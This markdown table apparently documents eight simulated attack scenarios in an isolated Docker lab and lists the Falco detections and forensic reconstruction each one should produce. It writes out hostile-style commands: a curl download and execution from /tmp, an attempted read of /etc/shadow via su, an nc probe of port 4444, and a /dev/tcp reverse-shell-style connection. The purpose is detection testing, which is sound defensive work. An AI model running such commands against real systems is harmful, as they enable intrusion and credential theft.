# Attack simulation scenarios (isolated lab, synthetic data, harmless)

All actions run through `docker exec` into `lab-victim`, which emulates an attacker who already has a foothold.
The lab network is `internal: true` (no internet). Nothing here is real malware.

| # | Scenario | Action performed | Expected Falco events | Expected artifacts | Expected reconstruction |
|---|---|---|---|---|---|
| 1 | Suspicious shell + recon | `sh -c 'id; whoami; uname -a'` | `FORENSIC Process Executed` for sh, id, whoami, uname | PROCESS x4 | Finding: *Shell executed* (OBSERVED, medium) |
| 2 | Download test script | `curl http://lab-webserver:8080/payload.sh -o /tmp/payload.sh` | Process (curl), Outbound Connection (:8080), File Write `/tmp/payload.sh` | PROCESS, NETWORK, FILE, FILE_CONTENT (script copy + SHA-256) | *Download tool executed* (OBSERVED, high) |
| 3 | Create / modify suspicious files | `chmod u+s`, run `/tmp/payload.sh` which writes `/tmp/.lab_marker` | Process, File Write (hidden file) | PROCESS, FILE, FILE_CONTENT | *Hidden file created*, *Executed from tmp*, *Downloaded file executed* (INFERRED), privilege-related chmod |
| 4 | Unauthorized access attempt | `su nobody -s /bin/sh -c 'cat /etc/shadow'` | Process (su, cat) | PROCESS | *Sensitive path referenced* (the failed open itself is not visible to Falco, only the command) |
| 5 | Synthetic secret access | `cat /srv/secrets/db_password.txt` | Process (cat), Sensitive File Read | PROCESS, FILE (content NOT stored: hash only) | *Sensitive path referenced* (OBSERVED, high) |
| 6 | Unusual outbound connection | `nc -zv lab-listener 4444` / `curl lab-webserver:9999` | Outbound Connection :4444 / :9999 | NETWORK | *Outbound to commonly abused port* (OBSERVED) |
| 7 | Reverse-shell-style demo | `bash -c 'exec 3<>/dev/tcp/lab-listener/4444; echo hi >&3'` | Process (bash with /dev/tcp), Outbound Connection :4444 | PROCESS, NETWORK | *Reverse-shell-style connection pattern* (INFERRED, high) |
| 8 | Container deletion | `docker stop` + `docker rm -f` | Docker events die/stop/destroy | LIFECYCLE x3 + final diff snapshot | Reconstruction runs **after deletion** from preserved evidence |

Every timeline entry is produced from events the sensor really observed during the run - nothing is pre-inserted.
